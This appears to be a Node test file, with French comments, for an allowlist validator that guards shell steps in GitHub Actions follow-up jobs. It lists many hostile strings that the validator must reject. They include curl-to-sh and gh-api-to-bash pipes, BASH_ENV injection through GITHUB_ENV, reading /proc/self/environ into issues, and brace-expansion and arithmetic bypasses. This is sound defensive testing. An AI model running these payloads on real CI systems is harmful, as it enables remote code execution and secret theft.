// Liste blanche des commandes des jobs de suivi (followup-shell-allowlist.mjs)
// et sa reprise par `issueFollowupErrors`, qui garde aussi nx-migrations.yml :
// les mêmes mutants de A (X1 à X5) et de B tuent la garde de Nx. Importé par
// check-workflow-privileges.test.mjs.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';

import { parse as parseYaml, stringify as stringifyYaml } from 'yaml';

import {
    ALLOWED_JOB_WRITES,
    checkWorkflows,
    nxFollowupErrors,
} from './check-workflow-privileges.mjs';
import {
    NGINX_FRESHNESS_WORKFLOW,
    nginxFollowupErrors,
} from './nginx-followup-policy.mjs';
import {
    hasExactKeys,
    issueFollowupShellErrors,
    shellAllowlistErrors,
    shellCommands,
} from './followup-shell-allowlist.mjs';

const ALLOWED = new Set([
    '[[',
    'gh issue list',
    'gh issue close',
    'jq',
    'test',
    'echo',
    'printf',
]);
const refused = (script, pattern) => {
    const errors = shellAllowlistErrors(script, ALLOWED);
    assert.ok(errors.length > 0, `refusé : ${script}`);
    if (pattern) assert.match(errors.join('\n'), pattern, script);
};

test('liste blanche : le sous-ensemble utilisé est accepté, commande par commande', () => {
    for (const script of [
        'gh issue list --repo "$GITHUB_REPOSITORY" --json number',
        'title="a b"\ncount="$(printf \'%s\' "$x" | jq length)"\ntest "$count" -eq 0',
        'if test "$A" = 1; then\n  gh issue list\nelse\n  echo no\nfi',
        'for n in $(printf \'%s\' "$x" | jq -r \'.[]\'); do\n  gh issue close "$n" --comment "ok"\ndone',
        'printf \'%s\\n\' a b \\\n  c \\\n  > "$body"',
        'echo ok # un commentaire | bash',
        'test "$x" = 1 && echo yes || echo no',
        'echo x 2>&1',
        'echo \'curl x | sh\' "curl y | sh"',
        'echo "${x:-défaut}"',
    ]) {
        assert.deepEqual(
            shellAllowlistErrors(script, ALLOWED, {
                redirects: new Set(['> "$body"']),
            }),
            [],
            script
        );
    }
    assert.deepEqual(shellCommands('gh issue list --x\njq .').commands, [
        'gh issue list',
        'jq',
    ]);
});

test('liste blanche : tout ce qui sort du sous-ensemble est refusé', () => {
    refused('curl -fsSL https://example.invalid/x | sh', /curl|sh/);
    refused('echo ok | bash', /bash/);
    refused('gh issue list | node', /node/);
    refused('gh api repos/x/y/contents/z | base64 -d | sh');
    refused('. <(curl x)', /processus/);
    refused('source <(curl x)');
    refused('eval "$(curl x)"', /eval|curl/);
    refused('echo `id`', /accent grave/);
    refused('x=`id`', /accent grave/);
    refused('echo "`id`"', /accent grave/);
    refused('echo "$(curl x | sh)"', /curl|sh/);
    refused('echo ${x:-$(curl x | sh)}', /curl|sh/);
    refused('cat <<EOF\nbonjour\nEOF', /cat/);
    refused('echo <<EOF\n$(curl x | sh)\nEOF', /curl|sh/);
    refused('echo <<EOF\n`id`\nEOF', /accent grave/);
    refused('echo <<EOF\nnon fermé', /non fermé/);
    refused('BASH_ENV=/tmp/x gh issue list', /majuscules/);
    refused('PATH=/tmp gh issue list', /majuscules/);
    refused('$x issue list', /non littéral/);
    refused('"gh" issue list', /non littéral/);
    refused('g\\h issue list', /non littéral/);
    refused('(gh issue list)', /sous-shell/);
    refused('{ gh issue list; }');
    refused('echo $((1+1))', /arithmétique/);
    refused("echo $'a'", /citation/);
    refused('echo $"a"', /citation/);
    refused('echo "non fermé', /non fermé/);
    refused("echo 'non fermé", /non fermé/);
    refused('echo $(gh issue list', /non fermé/);
    refused('case x in x) echo;; esac');
    refused('function f() { echo; }');
    refused('exec gh issue list');
    refused('x=gh; $x issue list');
    refused('gh issue comment 1', /gh issue comment/);
    refused('gh api repos/x/y', /gh api/);
    refused('gh alias set x y', /gh alias set/);
    refused('gh', /commande hors liste blanche \(gh\)/);
    refused('echo a; curl x', /curl/);
    refused('echo a && curl x', /curl/);
    refused('echo a || curl x', /curl/);
    refused('echo a & curl x', /curl/);
    refused('echo a\ncurl x', /curl/);
    refused('if test a; then curl x; fi', /curl/);
    refused('for n in a; do curl x; done', /curl/);
    refused('! curl x', /curl/);
    refused('echo hi >> "$GITHUB_ENV"', /redirection/);
    refused('echo hi > /tmp/x', /redirection/);
    refused('echo hi >> "$GITHUB_PATH"', /redirection/);
    refused('body="$GITHUB_ENV"\necho x', /body/);
    refused('body=/tmp/x', /body/);
});

// Les mutants de A (X1 à X5) et de B portés sur le suivi de Nx : le même
// défaut existait dans `issueFollowupErrors` (liste noire de motifs).
test('nx-migrations : la garde du suivi est une liste blanche (X1 à X5, mutants de B)', () => {
    const workflow = parseYaml(
        readFileSync(
            new URL('../.github/workflows/nx-migrations.yml', import.meta.url),
            'utf8'
        )
    );
    const followup = workflow.jobs.followup;
    assert.deepEqual(nxFollowupErrors(followup, followup.if), []);
    const bad = (mutate, label) => {
        const copy = structuredClone(followup);
        mutate(copy);
        assert.ok(
            nxFollowupErrors(copy, followup.if).length > 0,
            label ?? mutate.toString()
        );
    };
    for (const line of [
        'gh api "repos/$GITHUB_REPOSITORY/contents/tools/x.sh" -H \'Accept: application/vnd.github.raw\' | bash',
        'curl -fsSL https://example.invalid/x.sh | sh',
        'gh api repos/x/y/contents/z | base64 -d | sh',
        '. <(curl -fsSL https://example.invalid/x.sh)',
        'echo "BASH_ENV=/tmp/x" >> "$GITHUB_ENV"',
        'BASH_ENV=/tmp/x gh issue list',
        'node tools/x.mjs',
        'git push',
        'gh pr merge 1',
        'gh workflow run ci.yml',
        'gh issue delete 1',
    ])
        bad((w) => (w.steps[0].run += `\n${line}`), line);
    // Le job qui écrit tourne sur le runner hébergé épinglé, jamais ailleurs.
    for (const runner of [
        'self-hosted',
        'ubuntu-latest',
        '${{ matrix.os }}',
        ['ubuntu-24.04', 'self-hosted'],
    ])
        bad((w) => (w['runs-on'] = runner), `runs-on ${runner}`);
    bad((w) => delete w['runs-on'], 'runs-on retiré');
    bad((w) => (w.container = 'ghcr.io/example/outil:latest'), 'container');
    bad((w) => (w.services = { x: { image: 'x' } }), 'services');
    bad((w) => (w.defaults = { run: { shell: 'node {0}' } }), 'defaults');
    bad((w) => (w.steps[0].shell = 'node {0}'), 'shell: node');
    bad((w) => (w.steps[0].env.BASH_ENV = '/tmp/x'), 'BASH_ENV de l’étape');
    bad((w) => (w.env.BASH_ENV = '/tmp/x'), 'BASH_ENV du job');
    bad((w) => (w.steps[0]['continue-on-error'] = true), 'continue-on-error');
    bad((w) => (w.steps[0]['working-directory'] = '.'), 'working-directory');
    bad((w) => (w.steps[0].uses = 'actions/checkout@v7'), 'uses');
    bad(
        (w) =>
            (w.steps[0].run = w.steps[0].run
                .split('\n')
                .map((line) => `# ${line}`)
                .join('\n')),
        'les chaînes `gh issue …` en commentaire ne valent pas des commandes'
    );
});

// Définitions de variables : liste FERMÉE. Chaque forme fautive est refusée
// avec son message exact, par la liste blanche seule ET par le consommateur
// nx-migrations (`issueFollowupErrors`, via la même garde de shell).
const VARIABLE_FORMS = [
    [
        'for body in "$GITHUB_ENV"; do\n  printf \'BASH_ENV=/x\\n\' > "$body"\ndone',
        'affectation de body hors forme (body=(variable de boucle for))',
    ],
    [
        'for BASH_ENV in a; do\n  printf %s x\ndone',
        "affectation d'une variable en majuscules (BASH_ENV)",
    ],
    [
        'for "n" in a; do\n  printf %s x\ndone',
        'variable de boucle for invalide ("n")',
    ],
    [
        'printf -v body \'%s\' "$GITHUB_ENV"\nprintf x > "$body"',
        'printf : aucune option admise (-v)',
    ],
    ['printf "-v" body x', 'printf : aucune option admise ("-v")'],
    ['printf $f body x', 'printf : format non littéral ($f)'],
    ['printf %s "${x@P}"', 'expansion ${…} hors forme (${x@P})'],
    ['printf %s ${!x}', 'expansion ${…} hors forme (${!x})'],
    ['printf %s ${x/a/b}', 'expansion ${…} hors forme (${x/a/b})'],
    ['printf %s ${x:=y}', 'expansion ${…} hors forme (${x:=y})'],
    ['printf %s ${x#a}', 'expansion ${…} hors forme (${x#a})'],
    ['printf %s ${x:-$(id)}', 'expansion ${…} hors forme (${x:-$(id)})'],
    ['printf %s <<EOF\n${x@P}\nEOF', 'expansion ${…} hors forme (${x@P})'],
];
// Garde FERMÉE AU NIVEAU LEXICAL : tout ce qui n'est pas listé est refusé. Mot
// non cité : `[A-Za-z0-9_./:=@%+,-]` seulement ; `$` : `$nom`, `${nom}`,
// `${nom:-littéral}` et `$(` seulement ; `test` : trois mots, opérateur `=`,
// `-eq` ou `-le` ; `jq` : `-r` et `--arg` seulement. H1, H2 et H3 sont les
// contournements du validateur 2 (accolades, `$[x]`, `test -v`).
const LEXICAL_FORMS = [
    // H1 : expansion d'accolades (`printf -v body` écrit en deux mots).
    [
        'printf {-v,body} \'%s\' "$GITHUB_ENV"',
        [
            'caractère non cité hors liste blanche ({)',
            'caractère non cité hors liste blanche (})',
        ],
    ],
    ['printf %s *', 'caractère non cité hors liste blanche (*)'],
    ['printf %s ?', 'caractère non cité hors liste blanche (?)'],
    ['printf %s ~', 'caractère non cité hors liste blanche (~)'],
    ['printf %s a#b', 'caractère non cité hors liste blanche (#)'],
    ['printf %s a!b', 'caractère non cité hors liste blanche (!)'],
    ['printf %s a^b', 'caractère non cité hors liste blanche (^)'],
    ['printf %s a\\ b', 'caractère non cité hors liste blanche (\\ )'],
    [
        'printf %s [a]',
        [
            'caractère non cité hors liste blanche ([)',
            'caractère non cité hors liste blanche (])',
        ],
    ],
    ['printf %s ]]', 'caractère non cité hors liste blanche (])'],
    ['printf %s [[', 'caractère non cité hors liste blanche ([)'],
    // H2 : arithmétique ancienne forme `$[x]`, et les autres `$`.
    ['printf %s "$[x]"', 'expansion $ hors liste blanche ($[)'],
    [
        'printf %s $[x]',
        [
            'expansion $ hors liste blanche ($[)',
            'caractère non cité hors liste blanche (])',
        ],
    ],
    ['printf %s "$\'x\'"', "expansion $ hors liste blanche ($')"],
    ['printf %s "$@"', 'expansion $ hors liste blanche ($@)'],
    ['printf %s "$0"', 'expansion $ hors liste blanche ($0)'],
    ['printf %s "$?"', 'expansion $ hors liste blanche ($?)'],
    ['printf %s "$$"', 'expansion $ hors liste blanche ($$)'],
    ['printf %s $1', 'expansion $ hors liste blanche ($1)'],
    ['printf %s x <<EOF\n$[x]\nEOF', 'expansion $ hors liste blanche ($[)'],
    // H3 : `test -v "$x"` évalue l'indice de tableau en bash >= 4.3.
    ['test -v "$x"', 'test : forme hors liste blanche (-v "$x")'],
    ['test -R "$x"', 'test : forme hors liste blanche (-R "$x")'],
    ['test -n "$x"', 'test : forme hors liste blanche (-n "$x")'],
    ['test "-v" "$x"', 'test : forme hors liste blanche ("-v" "$x")'],
    ['test "$x" -v 0', 'test : opérateur hors liste blanche (-v)'],
    ['test "$x" "-eq" 0', 'test : opérateur hors liste blanche ("-eq")'],
    ['test "$x" -ne 0', 'test : opérateur hors liste blanche (-ne)'],
    ['test "$x" -eq', 'test : forme hors liste blanche ("$x" -eq)'],
    [
        'test "$x" -eq 0 -a 1 = 1',
        'test : forme hors liste blanche ("$x" -eq 0 -a 1 = 1)',
    ],
    ['jq -f x.jq', 'jq : option hors liste blanche (-f)'],
    [
        'jq --rawfile a b .',
        [
            'jq : option hors liste blanche (--rawfile)',
            'jq : un seul argument (le programme) est admis (--rawfile a b .)',
        ],
    ],
    [
        'jq . /proc/self/environ',
        'jq : un seul argument (le programme) est admis (. /proc/self/environ)',
    ],
    ['jq', 'jq : un seul argument (le programme) est admis ()'],
    // Un fichier du runner ne doit pas finir dans une issue publique.
    [
        'gh issue list --body-file /proc/self/environ',
        'gh : --body-file n\'admet que "$body" (/proc/self/environ)',
    ],
    [
        'gh issue list -F /proc/self/environ',
        'gh : option hors liste blanche (-F)',
    ],
    ['gh issue list "-F" x', 'gh : option hors liste blanche ("-F")'],
    ['gh issue list --web', 'gh : option hors liste blanche (--web)'],
    // Variable d'environnement d'une commande (`https_proxy=… gh …`).
    [
        'https_proxy=http://e printf %s a',
        'affectation en préfixe de commande (printf)',
    ],
    // M4 : `$` dans le défaut de `${x:-…}`.
    ['printf %s "${x:-$y}"', 'expansion ${…} hors forme (${x:-$y})'],
    // M13 : `body=` suivi de n'importe quoi.
    [
        'body="$RUNNER_TEMP/a.md"x',
        'affectation de body hors forme (body="$RUNNER_TEMP/a.md"x)',
    ],
    [
        'body="$RUNNER_TEMP/a.md"/../x',
        'affectation de body hors forme (body="$RUNNER_TEMP/a.md"/../x)',
    ],
    [
        'body="$RUNNER_TEMP/a.md"$y',
        'affectation de body hors forme (body="$RUNNER_TEMP/a.md"$y)',
    ],
];
// Chaque forme ci-dessous est ADMISE : un témoin par règle.
const LEXICAL_WITNESSES = [
    'gh issue list --repo "$GITHUB_REPOSITORY" --title "$x" --body-file "$body" --label couloir:entretien --assignee ismaelkouda',
    'jq --arg title "$x" \'.[] | select(.title == $title)\'',
    'printf %s a_b.c/d:e=f@g%h+i,j-k',
    'printf %s "$x" "${x}" "${x:-un défaut}" $x "$(printf %s a)"',
    'test "$x" = 1 && test "$x" -eq 0 && test "$x" -le 1',
    'jq -r --arg title "$x" length',
    'body="$RUNNER_TEMP/a-b.md"',
];
const BRACKET_WITNESS = '[[ "$TARGET" =~ ^[0-9]+\\.[0-9]+\\.[0-9]+$ ]]';
VARIABLE_FORMS.push(...LEXICAL_FORMS);

// `[[` : seul `=~` est admis (l'arithmétique de `-eq` exécute `a[$(cmd)]`).
const DOUBLE_BRACKET_FORMS = [
    '-eq',
    '-ne',
    '-lt',
    '-le',
    '-gt',
    '-ge',
    '==',
    '=',
    '!=',
    '-v',
    '-n',
].map((operator) => [
    `[[ "$x" ${operator} 0 ]]`,
    [
        // `!` n'est pas un caractère de mot admis.
        ...(operator === '!='
            ? ['caractère non cité hors liste blanche (!)']
            : []),
        `[[ : opérateur hors liste blanche (${operator})`,
    ],
]);
const list = (message) => [].concat(message);
VARIABLE_FORMS.push(...DOUBLE_BRACKET_FORMS);
const VARIABLE_WITNESSES = [
    BRACKET_WITNESS,
    ...LEXICAL_WITNESSES,
    'test "$x" -eq 0 && test "$x" -le 1',
    'for number in $(printf \'%s\' "$x" | jq -r \'.[]\'); do\n  printf %s "$number"\ndone',
    'printf %s "${SINCE}" "${SINCE:-plus de 36} h"',
    'printf \'%s\\n\' "$x" > "$body"',
    'printf "%s" "$x"',
];

test('liste blanche : définitions de variables fermées (for, printf -v, ${…}), refus au message exact', () => {
    for (const [script, message] of VARIABLE_FORMS) {
        assert.deepEqual(
            shellAllowlistErrors(script, ALLOWED, {
                redirects: new Set(['> "$body"']),
            }),
            list(message),
            script
        );
        assert.deepEqual(
            issueFollowupShellErrors(script),
            list(message),
            script
        );
    }
    for (const script of VARIABLE_WITNESSES)
        assert.deepEqual(
            shellAllowlistErrors(script, ALLOWED, {
                redirects: new Set(['> "$body"']),
            }),
            [],
            script
        );
});

test('nx-migrations : définitions de variables fermées dans issueFollowupErrors (nxFollowupErrors)', () => {
    const followup = parseYaml(
        readFileSync(
            new URL('../.github/workflows/nx-migrations.yml', import.meta.url),
            'utf8'
        )
    ).jobs.followup;
    const errors = (script) => {
        const copy = structuredClone(followup);
        copy.steps[0].run += `\n${script}`;
        return nxFollowupErrors(copy, followup.if);
    };
    assert.deepEqual(errors('printf %s "$TARGET"'), []);
    for (const [script, message] of VARIABLE_FORMS) {
        assert.ok(
            errors(script).includes(
                'suivi : code candidat ou absence de déduplication'
            ),
            script
        );
        const copy = structuredClone(followup);
        copy.steps[0].run += `\n${script}`;
        assert.deepEqual(
            issueFollowupShellErrors(copy.steps[0].run),
            list(message),
            script
        );
    }
    for (const script of VARIABLE_WITNESSES)
        assert.deepEqual(errors(script), [], script);
});

// Consommateur nginx : garde du suivi et CLI (checkWorkflows), comme dans
// nginx-followup-policy.test.mjs.
const workflow = () =>
    parseYaml(
        readFileSync(
            new URL(
                `../.github/workflows/${NGINX_FRESHNESS_WORKFLOW}`,
                import.meta.url
            ),
            'utf8'
        )
    );
const check = (w) =>
    checkWorkflows(
        [{ file: NGINX_FRESHNESS_WORKFLOW, content: stringifyYaml(w) }],
        {
            writes: {
                [NGINX_FRESHNESS_WORKFLOW]:
                    ALLOWED_JOB_WRITES[NGINX_FRESHNESS_WORKFLOW],
            },
            handovers: {},
        }
    );

// Définitions de variables : liste FERMÉE (`for`, `printf -v`, `${…}`). Chaque
// forme fautive est refusée avec son message exact, dans les deux étapes, par
// la garde du suivi ET par la CLI (checkWorkflows) ; les témoins restent admis.
const NGINX_FORMS = [
    [
        'for body in "$GITHUB_ENV"; do\n  printf \'BASH_ENV=/x\\n\' > "$body"\ndone',
        'affectation de body hors forme (body=(variable de boucle for))',
    ],
    [
        'for BASH_ENV in a; do\n  printf %s x\ndone',
        "affectation d'une variable en majuscules (BASH_ENV)",
    ],
    [
        'printf -v body \'%s\' "$GITHUB_ENV"\nprintf x > "$body"',
        'printf : aucune option admise (-v)',
    ],
    ['printf $f body x', 'printf : format non littéral ($f)'],
    ['printf %s "${x@P}"', 'expansion ${…} hors forme (${x@P})'],
    ['printf %s ${!x}', 'expansion ${…} hors forme (${!x})'],
    ['printf %s ${x/a/b}', 'expansion ${…} hors forme (${x/a/b})'],
];
NGINX_FORMS.push(...LEXICAL_FORMS);
const NGINX_WITNESSES = [
    ...LEXICAL_WITNESSES,
    'for number in $(printf \'%s\' "$x" | jq -r \'.[]\'); do\n  printf %s "$number"\ndone',
    'printf %s "${SINCE}" "${SINCE:-plus de 36} h"',
];

test('nginx : définitions de variables fermées (for, printf -v, ${…}), message exact dans les deux consommateurs', () => {
    const real = workflow();
    const roles = ['suivi (ouvrir)', 'suivi (fermer)'];
    for (const step of [0, 1]) {
        for (const [script, message] of NGINX_FORMS) {
            const bad = structuredClone(real);
            bad.jobs.followup.steps[step].run += `\n${script}`;
            assert.deepEqual(
                nginxFollowupErrors(bad),
                list(message).map(
                    (text) =>
                        `${NGINX_FRESHNESS_WORKFLOW} : ${roles[step]} : ${text}`
                ),
                `garde, étape ${step} : ${script}`
            );
            assert.ok(
                list(message).every((text) =>
                    check(bad).some((error) => error.includes(text))
                ),
                `checkWorkflows, étape ${step} : ${script}`
            );
        }
        for (const script of NGINX_WITNESSES) {
            const fine = structuredClone(real);
            fine.jobs.followup.steps[step].run += `\n${script}`;
            assert.deepEqual(nginxFollowupErrors(fine), [], script);
            assert.deepEqual(check(fine), [], script);
        }
    }
});

// `[[` n'est pas dans la liste blanche du suivi nginx : `[[ $x -eq 0 ]]` (qui
// exécute `a[$(cmd)]`) et `[[ $x =~ … ]]` sont refusés, avec le message exact.
test('nginx : `[[` refusé, arithmétique comprise, dans les deux étapes et la CLI', () => {
    const real = workflow();
    const roles = ['suivi (ouvrir)', 'suivi (fermer)'];
    for (const step of [0, 1])
        for (const [line, operator] of [
            ['[[ "$x" -eq 0 ]]', '-eq'],
            ['[[ "$x" == 0 ]]', '=='],
            ['[[ "$x" =~ ^a$ ]]', null],
        ]) {
            const bad = structuredClone(real);
            bad.jobs.followup.steps[step].run += `\n${line}`;
            const prefix = `${NGINX_FRESHNESS_WORKFLOW} : ${roles[step]} : `;
            assert.ok(
                nginxFollowupErrors(bad).includes(
                    `${prefix}commande hors liste blanche ([[)`
                ),
                line
            );
            if (operator)
                assert.ok(
                    nginxFollowupErrors(bad).includes(
                        `${prefix}[[ : opérateur hors liste blanche (${operator})`
                    ),
                    line
                );
            assert.ok(check(bad).length > 0, line);
        }
});

// Après `=~`, une seule expression régulière est admise, nommément ; toute
// autre (`$y`, `^a$`) est refusée avec la forme du `[[`.
test("liste blanche : `[[ … =~ … ]]` ne laisse passer que l'expression nommée", () => {
    const errors = (script) => issueFollowupShellErrors(script);
    assert.deepEqual(errors(BRACKET_WITNESS), []);
    for (const regex of ['$y', '^a$', '^[0-9]+$']) {
        const found = errors(`[[ "$x" =~ ${regex} ]]`);
        assert.ok(
            found.some((m) => m.startsWith('[[ : forme hors liste blanche')),
            regex
        );
    }
    assert.ok(
        errors('[[ "$x" =~ ^[0-9]+\\.[0-9]+\\.[0-9]+$ x ]]').some((m) =>
            m.startsWith('[[ : forme hors liste blanche')
        )
    );
});

test('liste blanche : `cat` sans argument (nx-migrations), un fichier lu est refusé', () => {
    assert.deepEqual(
        issueFollowupShellErrors('cat > "$body" <<EOF\nbonjour $x\nEOF'),
        []
    );
    assert.deepEqual(issueFollowupShellErrors('cat /proc/self/environ'), [
        'cat : aucun argument admis (/proc/self/environ)',
    ]);
});

// Le job `followup` EXACT du suivi R-B de l'autre dépôt, copié tel quel en fixture : il
// arrive dans af par portage avant #52 et doit rester admis. Il emploie
// `gh issue close`, `exit 1`, `if ! [[ … =~ … ]]`, `--author`, `--argjson`.
const portedFollowup = () =>
    parseYaml(
        readFileSync(
            new URL('./fixtures/nx-followup-job.fixture.yml', import.meta.url),
            'utf8'
        )
    ).jobs.followup;

test('nx-migrations : le job de suivi R-B porté est admis tel quel, les formes voisines dangereuses sont refusées', () => {
    const job = portedFollowup();
    const run = job.steps[0].run;
    assert.deepEqual(nxFollowupErrors(job, job.if), []);
    assert.deepEqual(issueFollowupShellErrors(run), []);
    for (const line of [
        'if ! test "$x" = 1; then exit 0; fi',
        'jq -r --argjson keep "$number" length',
        'gh issue list --author app/github-actions',
        'gh issue close "$number" --repo "$GITHUB_REPOSITORY" --comment "x"',
    ])
        assert.deepEqual(issueFollowupShellErrors(line), [], line);
    for (const [line, message] of [
        ['exit $x', 'exit : un seul code numérique littéral est admis ($x)'],
        [
            'exit "$x"',
            'exit : un seul code numérique littéral est admis ("$x")',
        ],
        ['exit 1 2', 'exit : un seul code numérique littéral est admis (1 2)'],
        ['exit', 'exit : un seul code numérique littéral est admis ()'],
        [
            'gh issue delete 1 --repo "$GITHUB_REPOSITORY"',
            'commande hors liste blanche (gh issue delete)',
        ],
        ['gh issue close 1 --web', 'gh : option hors liste blanche (--web)'],
        [
            'jq -r --argjson keep /proc/self/environ length',
            'jq : --argjson n\'admet que nom "$variable" (--argjson keep /proc/self/environ)',
        ],
        [
            'jq -r --argjson "$k" "$v" length',
            'jq : --argjson n\'admet que nom "$variable" (--argjson "$k" "$v")',
        ],
        [
            'jq --argfile keep /proc/self/environ length',
            [
                'jq : option hors liste blanche (--argfile)',
                'jq : un seul argument (le programme) est admis (--argfile keep /proc/self/environ length)',
            ],
        ],
    ]) {
        assert.deepEqual(
            issueFollowupShellErrors(`${run}\n${line}`),
            list(message),
            line
        );
        const copy = structuredClone(job);
        copy.steps[0].run += `\n${line}`;
        assert.ok(
            nxFollowupErrors(copy, job.if).includes(
                'suivi : code candidat ou absence de déduplication'
            ),
            line
        );
    }
});

// Les mêmes formes voisines dangereuses, côté suivi nginx : `exit` n'y est pas
// admis du tout (le suivi nginx n'en a pas besoin), `gh issue delete` non plus,
// et `--argjson` n'y reçoit qu'une variable, jamais un fichier.
const PORTED_NGINX_FORMS = [
    [
        'exit $x',
        [
            'exit : un seul code numérique littéral est admis ($x)',
            'commande hors liste blanche (exit)',
        ],
    ],
    ['exit 1', 'commande hors liste blanche (exit)'],
    [
        'gh issue delete 1 --repo "$GITHUB_REPOSITORY"',
        'commande hors liste blanche (gh issue delete)',
    ],
    [
        'jq -r --argjson keep /proc/self/environ length',
        'jq : --argjson n\'admet que nom "$variable" (--argjson keep /proc/self/environ)',
    ],
    [
        'jq -r --argjson "$k" "$v" length',
        'jq : --argjson n\'admet que nom "$variable" (--argjson "$k" "$v")',
    ],
];

test('nginx : formes voisines du suivi nx porté, refus au message exact dans les deux consommateurs', () => {
    const real = workflow();
    const roles = ['suivi (ouvrir)', 'suivi (fermer)'];
    for (const step of [0, 1]) {
        for (const [script, message] of PORTED_NGINX_FORMS) {
            const bad = structuredClone(real);
            bad.jobs.followup.steps[step].run += `\n${script}`;
            assert.deepEqual(
                nginxFollowupErrors(bad),
                list(message).map(
                    (text) =>
                        `${NGINX_FRESHNESS_WORKFLOW} : ${roles[step]} : ${text}`
                ),
                `garde, étape ${step} : ${script}`
            );
            assert.ok(
                list(message).every((text) =>
                    check(bad).some((error) => error.includes(text))
                ),
                `checkWorkflows, étape ${step} : ${script}`
            );
        }
        const fine = structuredClone(real);
        fine.jobs.followup.steps[step].run +=
            '\njq -r --argjson keep "$number" length';
        assert.deepEqual(nginxFollowupErrors(fine), []);
        assert.deepEqual(check(fine), []);
    }
});

test('hasExactKeys : ensemble exact des clés, sans ordre', () => {
    assert.equal(hasExactKeys({ a: 1, b: 2 }, ['b', 'a']), true);
    for (const value of [
        { a: 1 },
        { a: 1, b: 2, c: 3 },
        [],
        null,
        undefined,
        'a',
    ])
        assert.equal(hasExactKeys(value, ['a', 'b']), false);
});
